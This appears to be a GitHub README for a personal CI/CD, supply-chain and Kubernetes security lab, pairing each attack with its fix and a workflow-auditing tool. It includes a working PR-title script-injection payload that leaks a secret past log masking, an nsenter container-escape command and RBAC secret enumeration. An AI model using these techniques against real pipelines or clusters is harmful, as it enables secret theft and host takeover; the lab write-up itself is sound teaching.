# CI/CD, Cloud-Native & Supply-Chain Security Lab

A hands-on offensive-then-defensive lab I built, exploited, and remediated myself across the
areas an Offensive Security Engineer owns day to day: **GitHub Actions pipelines, the software
supply chain, and Kubernetes**. For each attack I built the vulnerability, exploited it with
captured evidence, then fixed it — and I wrapped the whole thing with a small custom auditing
tool.

> **Authorized lab.** Every target is my own or an intentionally-vulnerable training lab
> (Kubernetes Goat). No third-party systems were involved. For educational purposes.

---

## Why this lab

Modern breaches increasingly start in the pipeline, not the app: a poisoned GitHub Actions
workflow, a long-lived secret, an unsigned artifact, an over-privileged service account. This lab
walks each of those attack paths end to end.

| Phase | Focus | Outcome |
|-------|-------|---------|
| 1 | GitHub Actions security | Exploited a "pwn request" (RCE + secret exfiltration), then hardened it |
| 2 | Supply chain | SBOM, CVE scan, artifact signing, and a tampering demo caught by provenance |
| 3 | Kubernetes (Kubernetes Goat) | Recon, RBAC privilege escalation, container escape, network isolation |
| 4 | Custom tooling | A workflow-permission auditor that gates CI on the Phase 1 flaws |

---

## Phase 1 — GitHub Actions security

I built a private lab repository with a deliberately insecure workflow, exploited it, and shipped
a hardened version. The two workflows are in [`workflows/`](workflows/).

### The "pwn request" in one paragraph

GitHub's `pull_request_target` trigger runs a workflow in the context of the **base** repository —
so it has the repo's secrets and a `GITHUB_TOKEN` — but it fires for pull requests opened by
**anyone**, including untrusted forks. If such a workflow then checks out the PR's code, or drops
attacker-controlled fields (PR title, branch name, body) straight into a shell `run:` block, the
attacker gets code execution with access to the base repo's secrets. That pattern is the "pwn
request".

### The planted flaws (`pr-check.vulnerable.yml`)

| # | Flaw | Why it is dangerous |
|---|------|---------------------|
| 1 | `pull_request_target` | Untrusted PRs run with secret + token access |
| 2 | `permissions: write-all` | `GITHUB_TOKEN` can push code, approve PRs, publish packages |
| 3 | `actions/checkout@v4` (mutable tag) + checkout of PR `head.sha` | Attacker code runs privileged; supply-chain risk if the tag moves |
| 4 | PR **title** interpolated into `run:` | Script injection → arbitrary command execution |
| 5 | Secret `echo`-ed to the log | Credential leak to anyone who can read the log |
| 6 | Secret set at **job** level | The secret sits in the injectable step's environment |

The injection point:

```yaml
- name: Greet the PR
  run: |
    echo "Processing pull request titled: ${{ github.event.pull_request.title }}"
```

### Exploit

I opened a pull request whose **title** was the payload:

```
x"; echo "EXFIL:$(echo $DEPLOY_TOKEN|base64)"; id; whoami; echo "y
```

The Actions engine substitutes the title verbatim into the shell step. Job log:

```
Greet the PR | Processing pull request titled: x
Greet the PR | EXFIL:TEFCLUZBS0UtVE9LRU4teGVub243LWRvLW5vdC11c2UtMDAwMAo=
Greet the PR | uid=1001(runner) gid=1001(runner) groups=1001(runner),4(adm),100(users),112(docker),...
Greet the PR | runner
Fake deploy step | Deploying with token: ***
```

- `id` / `whoami` ran → **arbitrary command execution** on the runner.
- GitHub masks the raw secret (`Deploying with token: ***`), but base64-encoding **bypasses the
  masker**. The leaked string decodes to the (deliberately fake) lab secret:

```
$ echo "TEFCLUZBS0UtVE9LRU4teGVub243LWRvLW5vdC11c2UtMDAwMAo=" | base64 -d
LAB-FAKE-TOKEN-xenon7-do-not-use-0000
```

With `permissions: write-all`, that same injected step also holds a `GITHUB_TOKEN` with full
read/write over the repo.

### Remediation (`pr-check.hardened.yml`)

| Fix | Change |
|-----|--------|
| Trigger | `pull_request_target` → `pull_request` — fork code runs with **no secrets** and a read-only token |
| Permissions | `permissions: contents: read` at top level, scoped up only per job that needs it |
| Pinning | `actions/checkout` pinned to a full commit SHA; no checkout of untrusted `head.sha` |
| Injection | PR title passed via `env:` and referenced as `"$PR_TITLE"` — the shell sees data, never code |
| Secrets | No secret printed; long-lived `DEPLOY_TOKEN` replaced by **OIDC** (`id-token: write` + a cloud trust role) |

The injection-safe pattern:

```yaml
- name: Greet the PR
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: |
    echo "Processing pull request titled: $PR_TITLE"
```

Re-running the same payload against the hardened workflow does nothing: the title is data, no
secrets are present on the `pull_request` event, and the token is read-only.

---

## Phase 2 — Supply chain (SBOM + signing + provenance)

An **SBOM** is a full inventory of everything inside an artifact. **Signing** proves who built it
and that it has not changed. **Provenance** is the verifiable link between the two. I built a
small image, inventoried it, scanned it, signed it, and then proved that tampering is caught.

Tooling: `syft` (SBOM), `trivy` (CVE scan), `cosign` (signing). Target: a self-built
`python:3.12-slim` image with a few pinned dependencies.

### SBOM + CVE scan

`syft` produced an SPDX SBOM of **106 packages** (OS + python). `trivy` (identical results from the
image and from the SBOM alone):

| Target | Total | HIGH | MEDIUM | LOW |
|--------|-------|------|--------|-----|
| OS (Debian 13) | 233 | 53 | 83 | 68 (+29 unknown) |
| Python deps | 24 | 7 | 15 | 2 |
| **Total** | **257** | | | |

The dependency CVEs are what matter: `jinja2 3.1.0` carried **three sandbox-breakout RCEs**
(CVE-2024-56201, CVE-2024-56326, CVE-2025-27516); `requests 2.28.1` leaked credentials
(CVE-2023-32681, CVE-2024-47081); `urllib3 1.26.20` leaked headers on cross-origin redirects.

### Signing + tampering demo

I signed the image with `cosign` (local key pair + a local registry) and verified it → **Verified
OK**. Then I rebuilt the image with modified content, pushed it onto the **same tag**, and verified
again:

```
cosign verify ... localhost:5000/xenon7-lab:1.0
Error: no signatures found
Exit code: 10
```

**Lesson:** signatures bind to the **digest**, not the tag. A compromised artifact repository that
re-pushes a tampered image onto a trusted tag cannot reproduce the signature, so any consumer that
runs `cosign verify` before deploy rejects the forgery. That is the entire value of provenance.

---

## Phase 3 — Kubernetes (Kubernetes Goat)

I deployed [Kubernetes Goat](https://github.com/madhuakula/kubernetes-goat) (an intentionally
vulnerable cluster) on a local `kind` cluster and worked four attack paths, remediating each.

![Kubernetes Goat dashboard](screenshots/phase3-goat-dashboard.png)

### S1 — In-cluster recon
From a pod running as **root**, the API server correctly denied the default service account
(`403 ... cannot list resource "pods"`), **but** a sensitive key leaked straight through the pod
environment (`K8S_GOAT_VAULT_KEY=...`). Locking down the SA is not enough if secrets sit in plain
env vars. *Hardening:* `automountServiceAccountToken: false` and keep secrets out of the
environment.

### S2 — RBAC / privilege escalation
I found an insecure binding: a service account bound to `cluster-admin`.

```
auth can-i '*' '*' --as=system:serviceaccount:kube-system:superadmin   → yes
get secrets --all-namespaces:  default SA → no ,  superadmin SA → yes
```

Using it, I read secrets across the whole cluster — and one of them decoded to the **same value**
leaked via env in S1, chaining recon + RBAC abuse into full cluster compromise. *Hardening:*
delete the over-broad binding; `can-i get secrets` then goes **yes → no**.

### S3 — Container escape to the host
A pod ran with `privileged: true`, `hostPID: true`, `hostPath: /`. One command escaped to the
node:

![Container escape to the host node](screenshots/phase3-s3-container-escape.png)

```
nsenter -t 1 -m -u -i -n -p
→ hostname: kubernetes-goat-control-plane   (the node, not the pod)
→ Debian GNU/Linux 13, uid=0(root), /var/lib/kubelet visible
```

= **root on the host node.** *Hardening:* Pod Security Admission `enforce=restricted` then rejects
such a pod (`violates PodSecurity "restricted": host namespaces (hostPID=true), privileged, ...`).

### S4 — Network policy / workload isolation
On a Calico cluster (kind's default CNI does not enforce NetworkPolicy):

```
BEFORE (no policy):  client → wget server  → "Welcome to nginx!"     = reachable
APPLY default-deny-ingress
AFTER:               client → wget server  → download timed out       = BLOCKED / isolated
```

Without a NetworkPolicy any pod talks to any pod (free lateral movement / SSRF). Default-deny +
explicit allow is the baseline for workload isolation — and it only works if the CNI actually
enforces policy.

---

## Phase 4 — Custom security tooling

[`tools/gha-permission-auditor.py`](tools/gha-permission-auditor.py) is a static auditor (pure
Python 3 standard library, no dependencies) that scans GitHub Actions workflow YAML and flags the
exact red flags from Phase 1 — with line numbers and severities. Its exit code is `1` on any HIGH
finding, so it can gate a pipeline.

```bash
python3 tools/gha-permission-auditor.py .github/workflows/*.yml
```

![Auditor output: vulnerable vs hardened](screenshots/phase4-auditor-output.png)

Rules: `permissions: write-all` / missing permissions block, `pull_request_target` (escalated when
it checks out PR-head code), attacker-controlled context interpolated into a `run:` shell, actions
not pinned to a 40-char SHA, and secrets exposed in `run:`.

| Workflow | HIGH | MEDIUM | Verdict |
|----------|------|--------|---------|
| `pr-check.vulnerable.yml` | 4 | 1 | FAIL (exit 1) |
| `pr-check.hardened.yml` | 0 | 0 | PASS (exit 0) |

Every planted flaw from Phase 1 is caught on the vulnerable file; the hardened file is clean —
closing the offense → defense → automation loop.

---

## Repository layout

```
.
├── README.md                     this write-up
├── tools/
│   └── gha-permission-auditor.py custom CI workflow auditor
├── workflows/
│   ├── pr-check.vulnerable.yml    intentionally vulnerable (lab)
│   └── pr-check.hardened.yml      remediated version
├── screenshots/
└── LICENSE
```

---

## Scope & disclaimer

This is an **authorized lab for educational purposes**. All targets are my own repositories or
intentionally-vulnerable training labs (Kubernetes Goat). The `DEPLOY_TOKEN` and `k8s-goat-*`
values shown are deliberately fake / public lab values, not real credentials. Do not reuse the
vulnerable workflow in production.
